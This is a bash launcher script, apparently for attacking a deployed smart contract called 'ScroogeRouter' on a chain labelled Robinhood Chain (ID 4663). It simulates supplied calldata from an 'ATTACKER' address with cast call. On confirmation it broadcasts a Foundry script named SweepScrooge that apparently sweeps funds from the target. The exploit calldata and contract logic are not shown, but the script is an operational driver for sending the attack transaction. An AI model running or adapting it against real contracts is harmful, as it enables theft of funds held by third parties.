#!/usr/bin/env bash
set -euo pipefail
MODE="${1:---dry-run}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
: "${RPC_URL:?set RPC_URL (public or private RPC endpoint; never embed a key in a file)}"
: "${EXPECTED_CHAIN_ID:?set EXPECTED_CHAIN_ID (4663 for Robinhood Chain)}"
: "${TARGET:?set TARGET (ScroogeRouter address)}"
: "${CALLDATA:?set CALLDATA (0x... from broadcast/unsigned_txs.json)}"
ACTUAL_CHAIN="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$ACTUAL_CHAIN" != "$EXPECTED_CHAIN_ID" ]; then
  echo "ABORT: chain id mismatch (rpc=$ACTUAL_CHAIN expected=$EXPECTED_CHAIN_ID)" >&2
  exit 1
fi
if [ "$MODE" = "--dry-run" ] || [ "$MODE" = "--simulate" ]; then
  ATTACKER="${ATTACKER:-0x000000000000000000000000000000000000bEEF}"
  echo "DRY-RUN eth_call from ${ATTACKER} to ${TARGET} on chain ${ACTUAL_CHAIN}"
  cast call "$TARGET" --data "$CALLDATA" --rpc-url "$RPC_URL" --from "$ATTACKER"
  echo "DRY-RUN OK: no transaction signed or broadcast"
elif [ "$MODE" = "--broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-}" != "YES" ]; then
    echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES in env" >&2
    exit 1
  fi
  : "${PRIVATE_KEY:?set PRIVATE_KEY in env (never on command line)}"
  echo "BROADCAST requested on chain ${ACTUAL_CHAIN} target ${TARGET}"
  cd "$SCRIPT_DIR"
  forge script script/SweepScrooge.s.sol:SweepScrooge --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "usage: $0 [--dry-run|--simulate|--broadcast]" >&2
  exit 2
fi
